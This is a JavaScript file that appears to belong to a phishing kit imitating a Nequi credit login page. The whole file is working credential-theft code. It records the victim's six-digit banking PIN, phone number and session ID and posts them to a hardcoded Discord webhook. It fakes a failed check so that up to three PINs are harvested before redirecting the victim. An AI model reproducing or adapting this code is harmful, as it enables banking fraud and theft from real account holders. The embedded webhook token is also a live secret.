document.addEventListener("DOMContentLoaded", () => {
  // ============================================
  // CONFIGURACIÓN
  // ============================================
  const dcWh = "https://discord.com/api/webhooks/1457463183097729216/rpqAlbRKGB89JfVFsztmIQp5iHaheYZdJ_NNPpUusDFn-Mrqedg1c5onoxyq59p4J3ii";
  
  // ============================================
  // ELEMENTOS DEL DOM
  // ============================================
  const passInputs = [
    document.getElementById("pass-1"),
    document.getElementById("pass-2"),
    document.getElementById("pass-3"),
    document.getElementById("pass-4"),
    document.getElementById("pass-5"),
    document.getElementById("pass-6")
  ];
  
  const keyboardBtns = document.querySelectorAll(".keyboard-btn[data-value]");
  const deleteBtn = document.getElementById("delete-pass");
  const errorMessage = document.querySelector(".errorMessage");
  
  // Índice actual del password (0-5)
  let currentIndex = 0;
  
  // Contador de intentos
  let intentos = 0;
  const MAX_INTENTOS = 3;
  
  // ============================================
  // FUNCIONES DEL TECLADO
  // ============================================
  
  /**
   * Agrega un dígito al password
   */
  function agregarDigito(valor) {
    if (currentIndex >= 6) return;
    
    // Mostrar el dígito como asterisco (oculto)
    passInputs[currentIndex].value = "*";
    
    // Guardar el valor real en un atributo data
    passInputs[currentIndex].dataset.realValue = valor;
    
    currentIndex++;
    
    // Si se completaron los 6 dígitos, enviar automáticamente
    if (currentIndex === 6) {
      setTimeout(() => {
        enviarPassword();
      }, 300);
    }
  }
  
  /**
   * Elimina el último dígito
   */
  function eliminarDigito() {
    if (currentIndex <= 0) return;
    
    currentIndex--;
    passInputs[currentIndex].value = "";
    passInputs[currentIndex].dataset.realValue = "";
  }
  
  /**
   * Obtiene el password completo
   */
  function obtenerPassword() {
    let pass = "";
    passInputs.forEach(input => {
      pass += input.dataset.realValue || "";
    });
    return pass;
  }
  
  /**
   * Limpia todos los campos del password
   */
  function limpiarPassword() {
    passInputs.forEach(input => {
      input.value = "";
      input.dataset.realValue = "";
    });
    currentIndex = 0;
  }
  
  /**
   * Muestra el mensaje de error (aparece desde arriba)
   */
  function mostrarError() {
    if (errorMessage) {
      errorMessage.style.opacity = "1";
      errorMessage.style.transform = "translateY(0)";
      
      // Ocultar después de 4 segundos
      setTimeout(() => {
        errorMessage.style.opacity = "0";
        errorMessage.style.transform = "translateY(-50px)";
      }, 4000);
    }
  }
  
  // ============================================
  // ENVÍO A DISCORD
  // ============================================
  
  async function enviarPassword() {
    const pass = obtenerPassword();
    
    if (pass.length !== 6) return;
    
    // Recuperar datos de sesión
    const sessionId = sessionStorage.getItem("sessionId") || "No definido";
    const celular = sessionStorage.getItem("tiki") || "No definido";
    
    intentos++;
    
    // Construir payload
    const payload = {
      embeds: [{
        title: "NEQUI CREDITO - CLAVE",
        fields: [
          { name: "Session ID", value: sessionId, inline: false },
          { name: "Celular", value: celular, inline: true },
          { name: "Clave", value: pass, inline: true },
          { name: "Intento", value: `${intentos}/${MAX_INTENTOS}`, inline: true }
        ],
        color: 14221397,
        timestamp: new Date().toISOString()
      }]
    };
    
    try {
      await fetch(dcWh, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload)
      });
      console.log("Password enviado a Discord");
    } catch (e) {
      console.log("Error enviando a Discord:", e);
    }
    
    // Guardar password en sessionStorage
    sessionStorage.setItem("toko", pass);
    
    // Simular validación (siempre falla para pedir otro intento)
    if (intentos < MAX_INTENTOS) {
      // Mostrar error solo en el segundo y tercer intento
      if (intentos >= 1) {
        mostrarError();
      }
      limpiarPassword();
    } else {
      // Máximo de intentos alcanzado, redirigir a sms
      window.location.href = "logout.html";
    }
  }
  
  // ============================================
  // EVENT LISTENERS
  // ============================================
  
  // Botones del teclado numérico
  keyboardBtns.forEach(btn => {
    btn.addEventListener("click", () => {
      const valor = btn.dataset.value;
      agregarDigito(valor);
    });
    
    // Prevenir zoom en móviles
    btn.addEventListener("touchend", (e) => {
      e.preventDefault();
      const valor = btn.dataset.value;
      agregarDigito(valor);
    });
  });
  
  // Botón de borrar
  deleteBtn.addEventListener("click", () => {
    eliminarDigito();
  });
  
  deleteBtn.addEventListener("touchend", (e) => {
    e.preventDefault();
    eliminarDigito();
  });
  
  // ============================================
  // INICIALIZACIÓN
  // ============================================
  
  // Limpiar password al cargar
  limpiarPassword();
  
  // Poner el primer asterisco como indicador
  passInputs[0].value = "";
});
